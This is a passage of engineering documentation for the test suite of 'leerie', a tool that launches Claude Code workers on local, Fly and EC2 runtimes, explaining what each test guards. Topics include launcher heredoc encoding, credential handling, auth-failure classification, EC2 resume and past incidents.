**A name-keyed AST taint walk needs scope isolation or it swallows the module.**
`tests/test_turn_cap_signal.py`'s `_aliases` propagates taint by variable NAME with no
notion of scope, and was run over the whole module. One new assignment —
`cmd = _contained_claude_argv(..., max_turns=max_turns, ...)` — tainted the name `cmd`,
which is assigned in dozens of unrelated functions, and within the four fixpoint rounds
the cap set grew from a handful to **1201 names**: every name in the module. The scan
then reported `seconds < 0`, `min_age is None` and `found < MIN_CLAUDE_CLI` as
turn-ratio comparisons and failed a correct tree. It now analyses one top-level function
(with its nested defs) at a time; measured largest per-scope set is 2. Note the guard for
this cannot be a synthetic snippet — a minimal two-function reproduction does **not**
cascade, so it passes under both implementations; the discriminating assertion is a
property of the real module (no unrelated name tainted, per-scope set bounded).

## Under-specified fixture hides producer contract

**An under-specified fixture hides a producer-side contract.** Two files passed
`models={}` to `_run_phases`, which was invisible until `preflight` began reading
`models["classifier"]` and they raised `KeyError` before reaching the behaviour under
test. The fix is a real dict (derived from `WORKER_TYPES`, or a `defaultdict`), not a
`.get()` in production code — coercing there would have swallowed the contract violation
in exactly the way this file warns about elsewhere.

## No coverage target; launcher syntax check

No coverage target is set — the suite was introduced from scratch and a number
now would be arbitrary.
`tests/test_launcher_integrity.py` is the **only** thing that checks the
`leerie` launcher parses. CI does not: `shellcheck.yml` lints `scripts/*.sh`
and `scripts/remote/*.sh`, and the launcher has no `.sh` extension nor lives in
either, while `syntax.yml`
AST-parses Python only. No test runs shellcheck at all — every occurrence of
the word under `tests/` is prose describing this gap. So a `bash -n`-level
syntax error in a 7k-line launcher would otherwise ship green.
That check first appeared inside `test_leerie_commit.py`, a file about one
state field, where it was coverage by accident: restructuring that file would
have removed the launcher's only validation silently. It is now named and
owned, with a derived guard (`_files_checking_launcher_syntax`) asserting some
file still runs `bash -n` against the launcher — scanning `tests/` rather than
naming itself, so moving the check again is fine and deleting it is not. The
scan is **structural**: it walks each test file's AST for a `run(...)` call
whose argv list literal contains both `bash` and `-n` *and* references the
launcher, matching what this repo reaches for when the shape of a call is the
assertion (`test_state_fields`'s write sweep, `test_claude_p_call_sites`, the
`args.resume` branch walk). A text scan for those facts appearing *anywhere in
the same file* is not equivalent and was the first version: co-occurrence is
not connection, and `container-entry.sh` is `bash -n`-checked in
`test_container_entry_run_id.py`. Falsified — with the real check gutted and a
decoy file that runs `bash -n` on something else while mentioning `LAUNCHER`,
the text predicate matched both files and passed while coverage was gone; the
AST predicate fires. An anti-vacuity test requires the scan to find its own
file, so a broken scan fails as a broken scan. The parse suppresses warnings:
reading every test file surfaces other files' `SyntaxWarning`s, at least one
deliberate and documented as not-to-be-fixed (`test_ec2_seed_repo.py`'s `\/`).
**Known shortfall, deliberately not papered over:** `bash -n` does not catch
the backtick class — a balanced pair inside what reads as a comment is parsed
as command substitution, silently dropping that text from the script sent to a
remote machine. leerie has shipped that defect once; it was caught by diffing
`shellcheck -x leerie`, with `bash -n` clean throughout. Linting the whole
launcher with shellcheck is the real fix and needs a measured baseline of
pre-existing findings first.
`tests/launcher_blocks.py` is the **single** derivation of the launcher's
orchestrator launch blocks — the `child_env = dict(os.environ)` regions inside
each unquoted `<<PY` heredoc, one per remote runtime. It owns three constants
that would otherwise be replicated per consumer: the block marker, the `\nPY\n`
terminator, and the preamble window searched for the `--runtime` label. Both
`test_leerie_commit.py` (LEERIE_COMMIT forwarding) and
`test_bedrock_bearer_token.py` (stray-`${...}` and backtick scans) import
`launch_env_blocks()` from it — package-qualified as
`from tests.launcher_blocks import ...`, the same form every shared test module
here uses (`tests.ec2_stub`, `tests.conftest`), with no `sys.path` juggling:
`tests/__init__.py` exists, so `tests` is a real package. A neutral module
rather than a cross-test import
because the two consumers are unrelated concerns and neither should own it
(`tests/ec2_stub.py` is the precedent for the shape). It reads the launcher
itself rather than taking the source as an argument, so callers holding a `str`
or a `Path` are equally served.

**Why a shared module, not two local copies**: PRs #180–#183 each replaced a
hard-coded enumeration with a derivation after a missed instance shipped —
`ContextOverflow` in 1 of 9 capture guards, `leerie_commit` in 1 of 2
state-init branches, then 1 of 2 launch blocks (caught by a reviewer, not the
suite). A rule written twice drifts like a list written twice.
`tests/test_no_duplicate_launcher_blocks.py` applies the same discipline to
**bash** blocks: eight start-of-line markers (`_resolve_ec2_knob`,
`_state_dir_default`, `_resolve_seed_knob`, `ensure_image`,
`resolve_repo_image_tag`, the `config)` case arm, the
`# --- runtime-mode knob ---` block, the `_run_argv=(` array), each asserted
to appear exactly once and never at the start of a line in any test file.
Converting N13's five named files fixed those instances but not the rule:
three more reproductions were found afterwards, two already drifted —
`tests/test_launcher_state_mount.py` reproduced the `nerdctl run` argv
missing `--cidfile`, `--cgroupns=host`, `SECOPT`, the `LEERIE_*`
auto-forward and `${REPO_IMAGE_TAG:-$IMAGE_TAG}`;
`tests/test_launcher_runtime_knob.py` omitted `_RUNTIME_EXPLICIT` entirely —
a flag set at six sites and read by the resume auto-detect (`leerie:4127`,
`:4152`) with **zero coverage suite-wide**; deleting every assignment left
the suite green and now fails five tests. None of the copies produced a
wrong answer — they were blind, and would pass identically if the launcher
deleted the behaviour under test (anti-vacuity control:
`test_the_scan_can_find_a_reproduction` plants a copy and proves the scan
fires on it while still ignoring a legitimately quoted reference).

`tests/test_no_duplicate_launcher_splitters.py` enforces the single owner
(`tests/launcher_blocks.py`) with two anti-vacuity controls: the marker must
be found *inside* the owner, and at least two other files must actually
import `launch_env_blocks`. The load-bearing falsification breaks the
shared splitter and confirms both
consuming files fail — proof they share it rather than merely import it.

## LEERIE_COMMIT state field

`tests/test_leerie_commit.py` pins the `leerie_commit` state field, which
disambiguates `leerie_version`: `plugin.json` only moves on a
`chore(release):` commit while `install.sh` tracks `main`, so a run between
releases records the same version whether or not it carries a given fix. The
launcher computes the short sha and forwards it as `LEERIE_COMMIT`; the
orchestrator stores it adjacent to the version in `STATE_FIELDS` (so one
can't move without the other), reading the env var with `or None` — an empty
value arrives on a tarball install and `""` would render as a
real-but-blank sha in the PR footer. Launcher-side the `git` call carries
`2>/dev/null || true`, is forwarded explicitly with `-e`, and is **not** on
the forwarding denylist, unlike host-only `LEERIE_VERSION`.

**Two traps this file exists to pin, both shipped broken once.**

1. `_run_phases` initialises state in *two* branches (`if args.resume:` vs.
   the fresh-run `else:`), so a key must be written in both. The original
   test compared two strings that both live in the resume branch, so it
   passed while the field was absent from every fresh run — the common
   case. The replacement walks the AST, locates the `args.resume` `If` node,
   and requires the key in `body` **and** `orelse`, with an anti-vacuity
   control that the same walk finds `leerie_version` (known present in
   both). `tests/test_state_fields.py::test_no_resume_only_state_keys`
   *derives* the rule (`resume_keys - fresh_keys == set()`) for every key —
   `task`, `started_at`, `worker_count` are legitimately fresh-only and
   excluded. The walk (`_state_init_branch_keys`) has one owner
   (`tests/test_no_duplicate_state_walks.py`; a drifted copy would
   under-report `resume_keys`, passing the symmetry guard vacuously),
   matches `ast.unparse(n.test) == "args.resume"` exactly, and **raises** on
   an `st.data.update()`/`setdefault()`/augmented write inside either arm
   rather than silently missing it. `_BOTH_BRANCH_KEYS` pins the three
   fields that have actually shipped broken here (PRs #180–#183): the
   derived rule immediately found a third defect a hand-built tuple missed —
   `skip_coverage_check`, seeded only under `if args.resume:` since PR #162,
   silently inert on every fresh run while
   `tests/test_phase_planning_coverage_gate.py`'s `TestSkipCoverageCheck`
   reported full coverage because every test sets the key by hand. By
   contrast `dangerously_force_strict_output` (M7) is a record only — its
   behaviour comes from `caps["force_strict_output"]` ahead of the split, so
   both paths always honoured it and only attribution was lost.

2. The local `-e` forward covers only `--runtime local`; Fly and EC2 each
   build their own `child_env = dict(os.environ)` inside their own unquoted
   `<<PY` heredoc, and both must forward the value JSON-encoded
   (`_leerie_commit_json` / `_ec2_leerie_commit_json`) — the Fly name also
   needs the `${...}` allowlist in `tests/test_bedrock_bearer_token.py` or
   its stray-substitution scan fails.

**Both heredoc scans are derived**, over every launch block rather than the
one Fly slice they originally hard-coded: `_launch_env_blocks()` feeds both
the stray-`${...}` allowlist scan and the backtick scan, which used to cover
only a 31-line Fly slice and were blind to the EC2 heredoc — an unbound
`${VAR}` anywhere in an unquoted `<<PY` body aborts under `set -euo
pipefail`, and a balanced backtick pair is read as command substitution,
silently dropping that text (`bash -n` misses it; `shellcheck -x` catches
it). Falsified both ways: injecting either defect into the EC2 body fails
naming `ec2`, and the old slice provably did not contain it.

**`_child_env_blocks()` finds every `child_env = dict(os.environ)`** in the
launcher and requires each to forward the var, so a third runtime fails
automatically — a hard-coded version once shipped covering Fly only while
being *named* `..._fly_ec2_path_too`, and EC2 recorded null until a reviewer
caught it (anti-vacuity: at least two blocks must be found, each also
setting `USER_REPO`, known present in both).

## `--dangerously-force-strict-output` context-window regression

(DESIGN §7 *Forcing constrained decoding*, §6 *A client-side context
refusal*) — covered by three files. The flag owns `ANTHROPIC_BASE_URL`, and
the CLI treats any custom base URL as an **LLM gateway**, behind which it
can no longer confirm the answering model and falls back to a conservative
client-side context ceiling instead of Sonnet 5.5's native 1M, refusing
prompts *itself* at ~224K with a synthetic assistant message
(`model=<synthetic>`, usage all zeros, no API call).

`tests/test_strict_proxy_context_window.py` pins `_model_arg`: `sonnet`/
`opus` gain the `[1m]` suffix only while `_STRICT_PROXY` is active, `haiku`
never does (the alias can still resolve to Haiku 4.5, which rejects it), a
full model id passes through untouched, the suffix is not doubled,
`_ONE_M_CONTEXT_MODELS` is a subset of `MODEL_VALUES` (a typo would silently
disable the fix), and `claude_p`'s source builds
`--model` via `_model_arg(model)` with no bare `"--model", model,` left. The
suffix is deliberately **not** admitted to `MODEL_VALUES`: inert with the
proxy off, so setting it by hand could only break `haiku` where the alias
resolves to Haiku 4.5.

`tests/test_context_overflow_classifier.py` pins `_is_context_overflow` and
`ContextOverflow` against verbatim `result` envelopes. Both
`terminal_reason == "blocking_limit"` **and** the result text are required —
the reason alone is shared with other terminal arms, and `subtype` is a
misleading `"success"` that must never be keyed on. Gated on `is_error`,
exempting `_leerie_synthetic`, disjoint from both auth classifiers.
`ContextOverflow` subclasses `BaseException`, not `WorkerError` —
`_run_checked_loop` retries `WorkerError` for its whole round budget, pure
waste for a deterministic client-side refusal — and routes to a resumable
`EXIT_LOCKED` pause whose message never says "schema" (unclassified, this
surfaced as *"worker failed schema-valid output twice: Prompt is too
long,"* costing three misdiagnoses on 2026-08-06). Extracting the handler
arm must split on `"\n    except "`, not a bare `"except "`, which
truncates at the inner `except Exception:`.

## `scripts/verify-strict-schemas.py` exit codes

`tests/test_verify_strict_schemas_exit_codes.py` drives the maintainer
script's `main()` offline — `token`, `send` and `time.sleep` stubbed, so no
credentials, network or billable call — and pins how a response's status maps
to an exit code. A 5xx (503) or an overloaded 529 on the **control** exits 3
(inconclusive), not 2 (broken probe); the same statuses on a **schema** after
a good control exit 3 and name the schema as unchecked, never 1 (rejected).
The contrasts stay pinned: a control accepted (200) or refused with a non-400
4xx (a retired model's 404) exits 2, and a schema's 400 exits 1. Before
`gave_no_verdict` both sites hard-coded `(0, 429)`, so a busy server read as a
broken probe on the control and as a rejected schema in the sweep.

## Task-reference globbing (`_glob_task_references`)

`tests/test_task_file_globbing.py` covers a defect the same incident
surfaced but did **not** cause: markdown emphasis is stripped before glob
classification, since `*` is a `_GLOB_CHARS` member and `glob("*")` matches
every file in the repo root — measured, that handed the planner 18 files /
1.86 MB, including `LICENSE`, `.claude.json` and a prior run's 847 KB log.
Pinned: prose (`*`, `**`, `**Root**`, `_em_`, backticks) resolves nothing;
genuine references (`spec.md`, `tests/*.py`, `docs/DESIGN.md`,
`spec.{md,txt}`, a bolded path) still resolve; absolute paths and `../`
traversal resolve nothing — without that guard, separator-bearing tokens
reached **outside the repo** (`repo_root / "/bin/sh"` discards the root, so
`/bin/bash` matched a 1.4 MB binary), so containment is re-checked against
`repo_root.resolve()` independently; a task file never lists itself, while a
same-named file with different contents still does. Falsification: replaying
the pre-fix filter against the prose-only fixture matches 4 files where the
test expects none.


### `~` in task prose is approximation notation (2026-08-24)

Two runs died in `phase 2: planning` with `RuntimeError: Could not determine
home directory.`, raised by `Path("~17.9").expanduser()` from the task
sentence *"max 17,923,286 B (~17.9 MB)"*. Not environmental: `expanduser`
takes its `~user` branch for any `~` token whose first segment is non-empty,
`pwd.getpwnam("17.9")` raises `KeyError`, the string comes back unexpanded,
and pathlib converts that into `RuntimeError` — `HOME` is never read on that
branch, so it reproduces on a host with `HOME` set. The check is advisory
(one `log()` line, gates nothing), so the cost was a whole run for a warning.

Measured 2026-08-24 over the 518 task strings then stored under
`~/.leerie/*/runs/*/state.json` (a live corpus — re-running it later gives a
larger denominator): **62 distinct `~`-prefixed path-shaped tokens, 32 of
them prose, and all 32 raise**. Three of those 32 carry a
separator (`~2.5/subtask`, `~9/10`, `~14GB/64GB`), which is why the token rule
is home-*shape* (`~/…` or `~name/…`), not "contains a `/`" — a `/`-only rule
still crashes on three real corpus shapes. Differential falsification against
the same corpus: pre-fix **45 of 518** tasks raise, post-fix **0**, and the
473 non-raising tasks return byte-identical results.

The try/except is independently load-bearing: `~name/plan.md` for a name absent
from the password database is home-shaped, still raises, and must be *reported*
(it is genuinely unreadable), not propagated. Pinned by
`test_unknown_user_home_reference_is_flagged_not_raised` and, for the wrapper,
`test_advisory_never_gates_even_when_the_check_raises` — which executes
`_log_unreachable_task_references` against a check that really raises rather
than reading `phase_plan` for a `try` statement.


## EC2 read-mostly verbs (`accept-blocked`, `list`)

`accept-blocked` (validated `--runtime` against only `fly`/`local`,
mislabeling an EC2 run) and `list` (keyed its runtime view on
`fly-machine.json`/`LEERIE_FLY_APP`, rendering empty EC2 columns) are pinned
in `tests/test_ec2_launcher_readonly_verbs.py`. `accept-blocked` now
auto-detects EC2 (`_auto_detect_run_runtime`), accepts an explicit
`--runtime ec2`, and — mirroring the Fly wake-mutate-pause dance — wakes a
stopped instance, mutates `state.json` over SSH (`ec2_remote_exec`), mirrors
onto the host copy, and re-pauses only if this verb woke it, failing closed
on a missing `ec2_instance_id`. The wake must not fire the run-launch
teardown `resume_instance` arms: before the fix, both `accept-blocked` and
`accept-integration` exited into `decide_ec2_teardown`, which tried to fetch
from the instance they had just re-stopped and stamped `sync_failed_at` plus
a false "LEFT RUNNING" banner (`*_wake_does_not_fire_run_teardown`). Tests
invoke the real launcher against a stubbed `aws` composing
`tests/ec2_stub.py`'s instance tracking with an `ssh` stub that plays the
instance, running the remote command against a fixture `/work` with its
stdin attached.
`_collect_run_rows`/`_list_runs` now track an `is_ec2` axis alongside
`is_fly`, so `list --runtime ec2`/`--runtime local` filter correctly, a plain
`list` renders an EC2 status column without `LEERIE_FLY_APP`, and detection
works via the `ec2-instance.json` sidecar alone before `run.json` exists.
These `list` tests exercise `_list_runs()` directly (no launcher subprocess,
no AWS stub), mirroring `tests/test_list_runs.py`'s pattern.

## EC2 resume

`resume` routing a paused EC2 run through `resume_instance()` — distinct
from that function's own coverage in `tests/test_ec2_resume_instance.py` —
is pinned in `tests/test_ec2_launcher_resume.py` (reusing
`tests/test_ec2_e2e_provision.py`'s dispatch harness and `tests/ec2_stub.py`'s
`aws` stub, since EC2 resume lives inside the deep `RUNTIME=ec2` elif block
rather than the fast-path `stop` uses): a stopped instance issues exactly
one `start-instances` call and reaches `running`, no duplicate provisioning;
`LEERIE_EC2_SSH_TARGET` is re-resolved to the instance's NEW
`PublicIpAddress` (EC2 assigns a new public IP on every stop/start absent an
Elastic IP); `paused_at`/`pause_reason` clear and `ec2_instance_id` is
preserved; an already-`running` instance is an idempotent no-op; and neither
`terminate-instances` nor `delete-volume` is ever called, on both the
success and never-ready-timeout paths.

## Worker invocation layer

The worker invocation path is unit-tested only at the `claude_p` layer, via
a stubbed `_invoke` (`tests/test_no_result_event_retry.py`) — pinning the retry/envelope contract. `_invoke` itself (process spawn, stream
parsing, cgroup enrollment) needs a stub or live `claude` binary and lives
in a separate end-to-end tier.

## Credential resolution and expiry

The inverted credential-resolution precedence in
`_extract_claude_credentials_json` (DESIGN §6 *Credential strategy* —
`$CLAUDE_CODE_OAUTH_TOKEN` resolves ahead of Keychain and the on-disk file,
since a container cannot refresh a copied subscription token) is tested in
`tests/test_credential_precedence.py` (via `_invoke_helper` from
`tests/test_chain_credential_transport.py`): the env var wins over Keychain
(Darwin-only) and the file, wins over the file alone on non-Darwin, matches
`seed-auth.sh`'s independently-constructed JSON shape (extracted by regex so
the two can't silently diverge), Keychain still wins over the file when the
env var is unset, and no credential anywhere yields a clean rc 1.

It also pins the shape-validation gate rejecting a syntactically valid but
semantically empty Keychain/file blob (steipete/CodexBar#1844: a background
MCP-plugin OAuth flow overwrites the shared Keychain item with only
`{"mcpOAuth": {...}}`, dropping `claudeAiOauth`): an mcpOAuth-only blob
falls through to a file, or yields rc 1 with no fallback; a blob with
`claudeAiOauth` but an empty `accessToken` is rejected; both `mcpOAuth` and
a real `accessToken` together is still accepted. The synthesized blob's
mandatory `scopes:["user:inference"]` field (CLI 2.1.210 rejects a
scope-less blob as "Not logged in") is pinned byte-identical across all
three synthesized sites (`leerie`, `seed-auth.sh`, `ec2-seed-auth.sh`); the
always-forward `-e CLAUDE_CODE_OAUTH_TOKEN` injection (survives a headless
run past a copied file blob's `expiresAt`, anthropics/claude-code#21765)
sits *before* the credential-resolve `if`/`else`, not in the failure arm
where it was previously unreachable.

The paired best-effort expiry preflight, `_check_claude_credential_ttl` (a
no-op for the exempt long-lived-token path), is tested in
`tests/test_credential_ttl_preflight.py`: already-expired refuses and names
`claude /login`; inside the 90-minute threshold warns with the exact
ISO-8601 expiry and `claude setup-token` (replaying the b57027d3 incident's
expiry shape); a healthy TTL is silent; absent, malformed, or negative
(pre-1970 garbage) `expiresAt` all proceed silently (best-effort, not a hard
gate); the threshold is pinned at exactly 90 minutes — the launcher never
hard-codes an 8-hour assumption, since the community-reported range is
2–15h.

## Bedrock auth paths

The Bedrock bearer-token path (`AWS_BEARER_TOKEN_BEDROCK`, DESIGN §6
*Credential strategy*: preferred over the settings.json SSO/profile path
since a container cannot refresh a short-lived SSO token) is tested in
`tests/test_bedrock_bearer_token.py`: forwarded verbatim alongside
`CLAUDE_CODE_USE_BEDROCK` defaulting to `1` (confirmed live: the token alone
is a no-op without it) and an optional `AWS_REGION`; an explicit
`CLAUDE_CODE_USE_BEDROCK=0` still wins; the path never invokes
`bedrock_preflight()`/`aws sts get-caller-identity` and mounts no `~/.aws`;
it wins when both it and a settings.json flag are present; the pre-existing
SSO/profile path is unaffected when the bearer token is absent.

The Fly detached-launch heredoc has its own dedicated coverage for three
defects, since it is unquoted (`<<PY`) and substitutes shell expansions
inside inert-looking Python comment text: (1) a raw
`"${AWS_BEARER_TOKEN_BEDROCK}"` substitution let a `"`/`\`-bearing token
break out of the Python string literal and run as arbitrary code remotely —
fixed by JSON-encoding every heredoc-substituted value host-side, pinned by
`test_fly_heredoc_values_are_json_encoded_not_raw` and three live
end-to-end tests (`test_malicious_token_with_quote_does_not_break_out_of_python_literal`,
`test_malicious_token_with_backslash_does_not_break_out`,
`test_normal_token_unaffected_by_json_encoding`) that pipe the real
JSON-encoding lines through `python3 -`; (2) a first-draft fix comment
containing the literal text `${VAR}` crashed the launcher with `unbound
variable` under `set -u` on every Bedrock Fly launch — unconditional, worse
than the injection defect — pinned by
`test_child_env_heredoc_body_has_no_stray_unbound_var_substitution`; (3) a
balanced backtick pair in a comment was parsed by bash as command
substitution, a different mechanism unguarded by fix (1), silently dropping
that comment's text (caught by diffing `shellcheck -x leerie` against `git
stash`; `bash -n` misses it) — pinned by
`test_child_env_heredoc_body_has_no_backtick_characters`. All three were
falsified live (reintroduce, confirm red, confirm the fix turns it green).

`tests/test_bedrock_mode.py` covers the pre-existing SSO/profile path
(`detect_bedrock_mode()` / `bedrock_preflight()`), which shipped with zero
coverage: the 3-file merge and truthy-value matching (`1`/`true`/`yes`/`on`,
case-insensitive OR, tolerant of a malformed settings file), and
`bedrock_preflight()`'s three outcomes (missing `aws`, a failing `aws sts
get-caller-identity`, a valid SSO session), both via source-slicing rather
than reproducing the functions by hand.

## Terminal auth-failure classifier and routing

The `b57027d3…` incident — a container's expired OAuth session surfacing as
"worker failed schema-valid output twice" instead of a resumable pause — is
tested in `tests/test_terminal_auth_failure.py`: `_is_terminal_auth_failure`
is table-driven over the measured corpus (4 real strings positive,
mixed-case included; 8-string "API Error: …" corpus plus empty string
negative; the verbatim incident envelope true); gating mirrors
`_is_auth_or_quota_failure` (`False` without `is_error`, for
`_leerie_synthetic`, for a successful envelope discussing OAuth
legitimately, for a bare "oauth" substring — guarding the 2919-count
false-positive risk noted in the docstring — and for non-string `result`);
401/429/529 envelopes classify false here while true under
`_is_auth_or_quota_failure`, proving the two classifiers partition cleanly.
`claude_p()` routing tests replay the verbatim envelope through a stubbed
`_invoke`: completes in under 5 seconds rather than entering the ~300s
tenacity loop, raises `TerminalAuthFailure` not `WorkerError`; a control
with 401/429/529 envelopes still exhausts the real backoff loop before
raising `WorkerError`. Guards: an AST-based check (not substring — satisfied
by explanatory comments alone) that `main()`'s `except TerminalAuthFailure`
sets `exit_code = EXIT_LOCKED` (== 75) and mentions `resume`;
`_is_terminal_auth_failure` checked before `_is_auth_or_quota_failure`;
`TerminalAuthFailure` subclasses `BaseException` (propagates through
`asyncio.gather`) but not `WorkerError`. `tests/test_terminal_auth_routing.py`
covers the `claude_p`/`main()` seam separately (same assertions, plus
`_cleanup_on_abnormal_exit(st, full_purge=False)` and `abnormal = False`) —
doc-conformant per `docs/IMPLEMENTATION.md` §3 "Auth/quota backoff" after
commit `2652319` reverted an over-application of the reroute to the
transient-backoff case.

## A run on the host's login follows the host's login (#652)

`tests/test_host_login_followed.py` pins DESIGN §6 *The host refreshes; the
run follows*, each case on the real path:

- **The real launcher** with a stub `nerdctl` (`tests/launcher_stub_run.py`;
  `LEERIE_LOGIN_RELAY_SEC=1`). It checks the staged `.credentials.json`
  inside the mounted `$STAGE` against the host's login with
  `refreshToken` removed. After the host file is renewed while the container
  runs, the staged file is the renewed login, still without `refreshToken`,
  at mode 600.
- **The real `_invoke`**, only `asyncio.create_subprocess_exec` stubbed. The
  stub records the credentials the CLI would read from its
  `CLAUDE_CONFIG_DIR` at spawn.
  - A stale copy with a later relayed login: the CLI reads the relayed one.
  - A relayed login no later than the worker's own: the worker's own copy is
    left unchanged.
  - A relay that changes while the worker runs (`LOGIN_RELAY_SEC` patched
    small): the running worker's copy becomes the relayed login.
  - An unwritable configuration: the worker starts on its own copy and the
    failure is logged.

The fix is reverted one part at a time, and each reversion fails exactly the
test for that part:
- the relay is never started;
- `refreshToken` is kept;
- no renewal before the spawn;
- no renewal while the worker runs;
- the later-expiry comparison is dropped.

On origin/main the launcher case fails on the staged `refreshToken`, and the
`_invoke` cases fail because `_HOST_LOGIN` does not exist.

## A start the CLI refused is no worker output (#1095)

`tests/test_startup_refusal.py` pins DESIGN §6 *A start the CLI refused is no
worker output*, on the real `claude_p` with only `_invoke` stubbed (the #949
harness below, imported from `tests/test_refused_login_waits_for_relay.py`),
fed the verbatim #1095 envelope (`error_during_execution`, `num_turns: 0`, no
`result`, the message in `errors`, `startup_failure_reason:
org_config_refused`):

- with the relay staging a later login: run again on it, its result returned,
  two spawns and no schema re-prompt between them;
- with no relay: `TerminalAuthFailure` whose message is the CLI's `errors`
  sentence, after one spawn (main spawned twice and raised a schema
  `WorkerError`);
- a refused start for another cause (`cwd_unavailable`): `WorkerError` "claude
  refused to start the session (cwd_unavailable): …" after one spawn;
- `_classify_failure_kind`: `startup:auth`, `startup:cwd_unavailable`,
  `startup:unknown` (no typed cause), and `api_error` for a session that ran
  (`num_turns: 7`) or a `_leerie_synthetic` envelope;
- `_is_terminal_auth_failure` decides on the typed cause when no marker
  matches the message, and reads the message from `errors`.

## A gateway refusal of the account is a refused login (#1110)

`tests/test_gateway_account_refusal.py` pins DESIGN §6 *A gateway refusal of
the account is a refused login, read from the CLI's typed fields*, on the real
`claude_p` with only `_invoke` stubbed, fed the #1110 envelope
(`api_error_status: 403`, `api_error_type: permission_error`, `terminal_reason:
api_error`, "Claude Code can't use your Claude subscription…"):

- with no relay: `TerminalAuthFailure` carrying the CLI's message after one
  spawn, for `permission_error`/403 and `authentication_error`/401 (main spawned
  twice and raised "worker failed schema-valid output twice: 403");
- with the relay staging a later login (the #949 harness): run again on it, its
  result returned, two spawns;
- the class decides, not the status: the same 403 with no `api_error_type`
  keeps the schema loop (`WorkerError`, two spawns), and `rate_limit_error`/429,
  `overloaded_error`/529 are no account refusal and keep the backoff path;
- `_leerie_synthetic` and successful envelopes never match;
- `_classify_failure_kind`: `api_error:auth`, and `api_error` with no class.

## A refused login is terminal only once the relay has had its chance (#949)

`tests/test_refused_login_waits_for_relay.py` pins DESIGN §6 *A refused login
is terminal only once the relay has had its chance*:

- **The real `claude_p`**, only `_invoke` stubbed by a CLI that reads its login
  from its `CLAUDE_CONFIG_DIR` (copied by the real `_confined_cli_env` from a
  stand-in operator configuration), with `LEERIE_LOGIN_RELAY_EVERY_SEC=1`:
  - refused "OAuth token revoked" while the relay stages a later login 0.3 s
    later: run again on it, and its result is returned;
  - a transport drop, then a backoff retry refused while the relay stages a
    later login: run again on it, and its result is returned;
  - the worker's copy already renewed after the refusal: run again on it;
  - no later login: `TerminalAuthFailure` with the verbatim message, after
    the relay's cadence;
  - no relay (variable unset): `TerminalAuthFailure` at once;
  - re-run refused again with nothing newer: stops after the second spawn.
- **The real launcher** with a stub `nerdctl`: `-e
  LEERIE_LOGIN_RELAY_EVERY_SEC=<cadence>` in the container's argv, and named
  in `LEERIE_LAUNCHER_ENV`, when the relay runs; absent with a long-lived
  token, a host variable of that name included.

Mutation (`_await_later_login` always False, and the launcher's `-e`
removed): 6 of the 9 tests fail; the 3 that pass are the no-relay and parsing
cases, which hold either way. With only the backoff loop's retry routed back
around `_spawn_on_current_login`, exactly the backoff-retry test fails.

## 2026-07-19 incident: argv E2BIG and coverage-gate freeze

The 2026-07-19 incident (`argv-e2big-and-coverage-freeze`) — combined argv
E2BIG crash (root cause B) and coverage-gate freeze (root cause A) — has a
dedicated end-to-end harness in `tests/test_incident_2026_07_19.py`, backed
by synthetic, shape-matched fixtures
(`tests/fixtures/incident_2026_07_19/{shape.json,generate.py}`): task
51,142B, `subtask_views` 88,201B at `indent=2`, 114 subtasks, a 15-item
CLAUDE.md heading harvest split into 3 uncoverable convention items and 12
other headings — the real internal-audit task file is deliberately not
committed. `TestRootCauseB_ArgvE2BIG` pins that the generated ~150KB payload
exceeds `MAX_ARG_STRLEN` (131,071B) as a single string, and that `claude_p`'s
real `build()` closure constructs no argv element over that ceiling, routing
the prompt over stdin and the appended system prompt through
`--append-system-prompt-file`. `TestRootCauseA_CoverageFreeze` pins the
incident's exact 15-item harvest shape and that the mechanism which froze on
it (`extract_task_file_structure`, `_is_uncoverable_convention_item`,
`check_task_file_coverage`, `_dedup_frozen_coverage_issues`) is deleted
rather than guarded — coverage is now `task_coverage_judge`'s job, so the
freeze class cannot recur. `TestBothRootCausesComposeOnOnePayload` runs both
halves against the same fixtures in one test.

## Piped/decoupled-streaming exit path: wall-clock hang bound

`tests/test_decoupled_streaming_hang_bound.py` covers a gap
`test_log_file_persistence.py`/`test_log_file_wiring.py` leave open: both
of those use a `nerdctl` stub that writes and returns synchronously, so
neither ever exercises a background process that keeps the container's
stdout stream open past the stub's own exit -- the SSH-mux / broker
failure mode the file-based `_run_log` + launcher-owned `tail -f` design
(leerie:8811-8826) exists to route around. This test's stub forks a
detached grandchild that inherits stdout and sleeps well past the
harness's own completion, then asserts the harness still returns well
under a fixed wall-clock ceiling -- proving a lingering fd-holder can't
block the harness because `_run_log` redirects to a plain file, not a
pipe.

## Interactive (`-it`, `script`(1)-teed) exit path: wall-clock hang bound

`tests/test_interactive_script_hang_bound.py` closes the same class of gap
against the interactive branch (leerie:8877-8886, the non-Darwin
`script -qe -c "$_nerdctl_run_quoted" -a "$_log_tee_target"` block) that
`tests/test_decoupled_streaming_hang_bound.py` closed for `_run_log`.
DESIGN.md:2613-2614 asserts the interactive path "has a real pty and thus
no hang," but `test_log_file_wiring.py`'s existing interactive coverage
(`test_interactive_tty_path_is_teed_via_script` et al.) only proves the
teed output is byte-correct with a `nerdctl` stub that writes and returns
synchronously -- it never puts the `script`(1) pty allocation itself
under the lingering-background-holder condition DESIGN.md's own hang
writeup describes. This test's stub backgrounds a detached grandchild
that inherits the `script`-allocated pty as its stdout and sleeps well
past the stub's own exit, then asserts the harness still returns under a
fixed wall-clock ceiling -- putting the pty's claimed hang-proofing under
the same adversarial load, rather than merely asserting it by argument.

## Classification-gate non-convergence: the monotonic keep-list

**Run `47ee1e9e` (v0.29.0) died at phase 1 without reaching a planner.**
`judge_confirmed` in `phase_classification_gate` was monotonic: a category
confirmed in an early round could never be dropped when a later round
concretely objected to it. Round 0 reviewed `[bug-fixing, documentation]`
clean and asked for `testing`; round 1 objected to `documentation` once
`testing` had joined. The re-classify prompt then carried
`MISCATEGORIZATION (spurious_category): documentation` and "keep every one of
them in your category set: ['bug-fixing', 'documentation', 'testing']" in the
same message — an instruction no classifier can satisfy. Three judge rounds,
two re-classifies, dead before any provision or plan spend.

**The fix must not depend on why the verdict changed, because the corpus
cannot tell us.** Counting every case where a category the judge had confirmed
(reviewed without objection, or itself requested) later drew an evidenced
`spurious_category`: **16 instances across 7 of the 432 runs that invoked the
judge (1.6%), and in none was the later verdict rendered against an identical
category set.** That rules out a *proven* self-contradiction; it establishes
nothing about whether the judge refined its view. In this run's own transcript
it plainly did not: round 0 asserts the fix "will require updating
docs/architecture.md and docs/playbook.md", rounds 1 and 2 assert no
documentation deliverable is evidenced, and neither reversal mentions
`testing` — they argue a round-independent fact about the task that would have
applied equally in round 0.

